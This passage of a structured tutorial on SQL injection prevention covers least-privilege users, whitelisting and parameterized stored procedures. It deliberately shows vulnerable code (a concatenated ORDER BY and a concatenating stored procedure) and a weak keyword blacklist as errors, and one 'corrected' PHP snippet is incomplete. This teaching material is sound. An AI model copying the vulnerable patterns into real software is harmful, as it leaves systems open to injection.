                                explanations: [
                                    "ORMs are widely used in modern web development to reduce SQL injection risk."
                                ]
                            },
                            {
                                description: "Applying least privilege in database",
                                codeExamples: [
                                    {
                                        description: "SQL to create a limited user for application",
                                        code: "CREATE USER 'app_user'@'localhost' IDENTIFIED BY 'strong_password';\nGRANT SELECT, INSERT, UPDATE ON mydb.* TO 'app_user'@'localhost';\n-- No DELETE, DROP, or administrative privileges",
                                        explanations: [
                                            "The application user can only perform necessary operations on the database.",
                                            "Even if SQL injection occurs, the attacker cannot drop tables or access other databases.",
                                            "This limits the impact of a successful attack."
                                        ]
                                    }
                                ],
                                outputExample: {
                                    outputCode: "-- User 'app_user' created with limited privileges.",
                                    explanations: [
                                        "Attempts to execute DROP TABLE or access system tables will be denied.",
                                        "This is a critical defense-in-depth measure."
                                    ]
                                },
                                explanations: [
                                    "Least privilege is essential for minimizing damage from SQL injection."
                                ]
                            }
                        ]
                    },
                    {
                        header: "Real-World Cases",
                        definitions: [
                            "After major SQL injection breaches, many organizations adopted parameterized queries and ORMs to eliminate the vulnerability class.",
                            "PCI DSS Requirement 6.5 specifically mandates that applications be protected against injection flaws, leading to widespread use of prepared statements in payment systems.",
                            "Modern frameworks like Django, Ruby on Rails, and Laravel have built-in ORM layers that prevent SQL injection by default, reducing the incidence of such vulnerabilities."
                        ]
                    },
                    {
                        header: "Common Errors",
                        examples: [
                            {
                                description: "Using blacklist filtering instead of whitelist",
                                codeExamples: [
                                    {
                                        description: "Incorrect: blocking known bad keywords",
                                        code: "function sanitize(input) {\n    const blacklist = ['SELECT', 'UNION', 'DROP', '--'];\n    return input.replace(/SELECT|UNION|DROP|--/gi, '');\n}",
                                        explanations: [
                                            "Attackers can bypass by using encoding, comments, or case variations.",
                                            "Blacklist is not reliable.",
                                            "Solution: use whitelist (allow only known good patterns)."
                                        ]
                                    },
                                    {
                                        description: "Corrected: whitelist numeric input",
                                        code: "if (!/^\\d+$/.test(input)) {\n    throw new Error('Invalid input');\n}\n// Now input is safe for numeric context",
                                        explanations: [
                                            "Regular expression allows only digits.",
                                            "This ensures the input is a number, not SQL.",
                                            "Combine with parameterization for full safety."
                                        ]
                                    }
                                ],
                                explanations: [
                                    "Blacklist approaches are inherently flawed; whitelist is the only reliable validation."
                                ]
                            },
                            {
                                description: "Forgetting to parameterize dynamic ORDER BY or table names",
                                codeExamples: [
                                    {
                                        description: "Incorrect: concatenating column name for ORDER BY",
                                        code: "$order = $_GET['order'];\n$query = \"SELECT * FROM users ORDER BY $order\";",
                                        explanations: [
                                            "Parameterized queries cannot be used for identifiers like column names.",
                                            "If the input is not validated against a whitelist, injection is possible.",
                                            "Solution: map allowed values to actual column names."
                                        ]
                                    },
                                    {
                                        description: "Corrected: whitelist mapping",
                                        code: "$allowed_columns = ['id', 'username', 'email'];\nif (!in_array($_GET['order'], $allowed_columns)) {\n    $order = 'id';\n}\n$query = \"SELECT * FROM users ORDER BY $order\";",
                                        explanations: [
                                            "The input is checked against a fixed list.",
                                            "Only valid column names are used.",
                                            "No user input directly enters the query."
                                        ]
                                    }
                                ],
                                explanations: [
                                    "Identifiers require special handling because they cannot be parameterized."
                                ]
                            },
                            {
                                description: "Believing stored procedures are automatically safe",
                                codeExamples: [
                                    {
                                        description: "Incorrect: stored procedure that concatenates input",
                                        code: "CREATE PROCEDURE GetUser\n    @username NVARCHAR(50)\nAS\nBEGIN\n    DECLARE @sql NVARCHAR(MAX)\n    SET @sql = 'SELECT * FROM users WHERE username = ''' + @username + ''''\n    EXEC sp_executesql @sql\nEND",
                                        explanations: [
                                            "The stored procedure builds a dynamic query with concatenation.",
                                            "It is vulnerable to SQL injection.",
                                            "Stored procedures are not safe by default; they must also use parameterization."
                                        ]
                                    },
                                    {
                                        description: "Corrected: parameterized dynamic SQL",
                                        code: "CREATE PROCEDURE GetUser\n    @username NVARCHAR(50)\nAS\nBEGIN\n    DECLARE @sql NVARCHAR(MAX)\n    SET @sql = 'SELECT * FROM users WHERE username = @username'\n    EXEC sp_executesql @sql, N'@username NVARCHAR(50)', @username\nEND",
                                        explanations: [
                                            "The dynamic SQL uses a parameter for the username.",
                                            "This eliminates injection risk.",
                                            "Always parameterize even inside stored procedures."
                                        ]
                                    }
                                ],
                                explanations: [
                                    "The safety of stored procedures depends on how they are written."
                                ]
                            }
                        ]
                    },
                    {
                        header: "References",
                        references: [
                            "OWASP SQL Injection Prevention Cheat Sheet - https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html",
                            "OWASP Query Parameterization Cheat Sheet - https://cheatsheetseries.owasp.org/cheatsheets/Query_Parameterization_Cheat_Sheet.html",
                            "PortSwigger SQL Injection Prevention - https://portswigger.net/web-security/sql-injection/preventing"
                        ]
                    }
                ]
            }
        ]
    }
]